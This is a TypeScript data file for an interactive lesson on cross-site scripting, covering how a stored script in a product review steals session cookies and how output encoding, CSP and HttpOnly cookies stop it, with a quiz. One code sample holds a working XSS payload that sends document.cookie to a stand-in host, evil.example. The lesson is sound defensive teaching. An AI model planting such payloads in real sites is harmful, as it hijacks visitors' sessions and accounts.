import type { Lesson } from "../types";

export const xss: Lesson = {
  slug: "cross-site-scripting",
  title: "Cross-site scripting (XSS)",
  summary:
    "A comment that is really a program. The site stores it, the next visitor's browser runs it, and their session walks out of the door.",
  minutes: 10,
  overview: [
    "A browser runs any script that arrives as part of a page, and it gives that script the full powers of the site it came from: it can read the page, send requests as the logged-in user, and read cookies that are not specially protected.",
    "Cross-site scripting, XSS, is what happens when a site puts text supplied by one user into a page shown to another without making it safe first. If that text contains a script tag, the visitor's browser cannot tell it from the site's own code and runs it.",
    "There are three common shapes. Stored XSS sits in the site's database, in a comment or a profile, and hits everyone who views it. Reflected XSS bounces off a single request, usually from a crafted link. DOM-based XSS happens entirely in the page's own JavaScript. The defence is the same idea each time: treat user text as text.",
  ],
  takeaways: [
    "XSS runs the attacker's script in the victim's browser with the site's authority.",
    "The cause is user input placed into a page without encoding it for that context.",
    "Output encoding turns < into &lt; so the browser shows the characters instead of running them.",
    "Add depth: a Content Security Policy to limit which scripts may run, and HttpOnly cookies that scripts cannot read.",
  ],
  actors: [
    {
      id: "attacker",
      name: "Attacker",
      icon: "attacker",
      x: 12,
      y: 28,
      role: "An ordinary user of the site who posts content with a script hidden in it.",
      hostile: true,
    },
    {
      id: "site",
      name: "Website",
      icon: "app",
      x: 50,
      y: 28,
      role: "A shop with product reviews. It stores what users write and includes it in pages for other users.",
    },
    {
      id: "victim",
      name: "Victim's browser",
      short: "Victim",
      icon: "browser",
      x: 88,
      y: 28,
      role: "A logged-in customer. Their browser trusts everything that arrives in a page from the site.",
    },
    {
      id: "evil",
      name: "Attacker's server",
      short: "Evil server",
      icon: "server",
      x: 50,
      y: 84,
      role: "A machine the attacker controls, waiting to receive whatever the injected script sends.",
      hostile: true,
    },
  ],
  steps: [
    {
      title: "A site that shows user content",
      body: "A customer opens a product page. The site builds the page from its template plus every review stored for that product, and sends the lot as HTML.",
      messages: [
        { from: "victim", to: "site", label: "GET /product/42" },
        { from: "site", to: "victim", label: "page + reviews", tone: "safe" },
      ],
    },
    {
      title: "The attacker posts a “review”",
      body: "The attacker submits a review whose text is a script tag. To the site it is just a string, and it is saved in the database alongside the honest reviews.",
      messages: [{ from: "attacker", to: "site", label: "review: <script>…</script>", tone: "danger" }],
      badges: { site: "stored with the reviews" },
      tones: { site: "warn" },
      code: {
        label: "The review text",
        text: "Great product!\n<script>\n  fetch('https://evil.example/c?' + document.cookie)\n</script>",
      },
    },
    {
      title: "The site serves it to everyone",
      body: "The next customer opens the same page. The site pastes each stored review into the HTML unchanged, script tag and all, and sends it out.",
      messages: [
        { from: "victim", to: "site", label: "GET /product/42" },
        { from: "site", to: "victim", label: "page + attacker's script", tone: "danger" },
      ],
      tones: { site: "danger" },
    },
    {
      title: "The browser runs it",
      body: "The victim's browser reads the page from top to bottom. It reaches a script tag and runs it, exactly as it would for the site's own code. Nothing looks wrong on screen.",
      focus: ["victim"],
      badges: { victim: "runs script as the site" },
      tones: { victim: "danger" },
    },
    {
      title: "The session cookie leaves",
      body: "The script reads the victim's session cookie, the token that says “this browser is logged in as this customer”, and sends it to the attacker's server in an ordinary web request.",
      messages: [{ from: "victim", to: "evil", label: "session=8f3a…c1", tone: "danger" }],
      tones: { victim: "danger" },
    },
    {
      title: "The attacker becomes the victim",
      body: "The attacker puts the stolen cookie into their own browser. The site sees a valid session and serves the victim's account: orders, address, saved payment methods. No password was needed.",
      messages: [
        { from: "evil", to: "attacker", label: "stolen cookie", tone: "danger", dashed: true },
        { from: "attacker", to: "site", label: "Cookie: session=8f3a…c1", tone: "danger" },
      ],
      badges: { site: "“Welcome back, Maya”" },
    },
    {
      title: "The fix: encode on output",
      body: "The site encodes user text as it places it in the page: < becomes &lt; and > becomes &gt;. The browser now displays the characters instead of treating them as a tag. The review looks odd and does nothing.",
      messages: [
        { from: "victim", to: "site", label: "GET /product/42" },
        { from: "site", to: "victim", label: "&lt;script&gt;… shown as text", tone: "safe" },
      ],
      badges: { victim: "nothing runs" },
      tones: { site: "safe", victim: "safe" },
    },
    {
      title: "Two more layers",
      body: "Marking the session cookie HttpOnly hides it from every script, so even a successful injection cannot read it. A Content Security Policy tells the browser which script sources are allowed, and inline scripts from a comment are not among them.",
      messages: [{ from: "victim", to: "evil", label: "blocked by policy", tone: "danger", blocked: true }],
      badges: { site: "CSP + HttpOnly cookie" },
      tones: { site: "safe" },
    },
  ],
  terms: [
    {
      term: "Session cookie",
      meaning: "A random token the site gives your browser after login. Whoever presents it is treated as you.",
    },
    {
      term: "Output encoding",
      meaning: "Replacing characters that have meaning in HTML, such as < and \", with harmless equivalents when inserting text into a page.",
    },
    {
      term: "Content Security Policy (CSP)",
      meaning: "A response header listing where scripts may be loaded from. Anything else is refused by the browser.",
    },
    {
      term: "HttpOnly",
      meaning: "A cookie flag that stops JavaScript from reading the cookie. The browser still sends it with requests.",
    },
  ],
  lab: {
    id: "xss-lab",
    title: "Break a guestbook, then fix it",
    goal: "Post a comment that would run as script in other visitors' browsers, then switch on output encoding and post it again.",
  },
  quiz: [
    {
      question: "Where does an XSS payload actually run?",
      options: ["On the web server", "In the database", "In the browser of whoever views the page"],
      answer: 2,
      why: "The server only stores and forwards the text. It is the visitor's browser that interprets it as script.",
    },
    {
      question: "Why is stored XSS usually more serious than reflected XSS?",
      options: [
        "It needs no crafted link: everyone who views the page is hit",
        "It can only target administrators",
        "It encrypts the database",
      ],
      answer: 0,
      why: "Stored payloads are served by the site itself to every visitor. Reflected XSS needs each victim to open a special link.",
    },
    {
      question: "A site encodes < as &lt; when showing comments. What does a visitor see for a comment containing a script tag?",
      options: [
        "Nothing; the comment is deleted",
        "The script tag as literal text, and nothing runs",
        "A pop-up from the script",
      ],
      answer: 1,
      why: "Encoding tells the browser to display the character rather than start a tag. The text is shown, not executed.",
    },
  ],
  resources: [
    {
      label: "PortSwigger Web Security Academy: cross-site scripting (free labs)",
      url: "https://portswigger.net/web-security/cross-site-scripting",
    },
    {
      label: "OWASP XSS prevention cheat sheet",
      url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
    },
  ],
  room: "Become a Hacker",
};
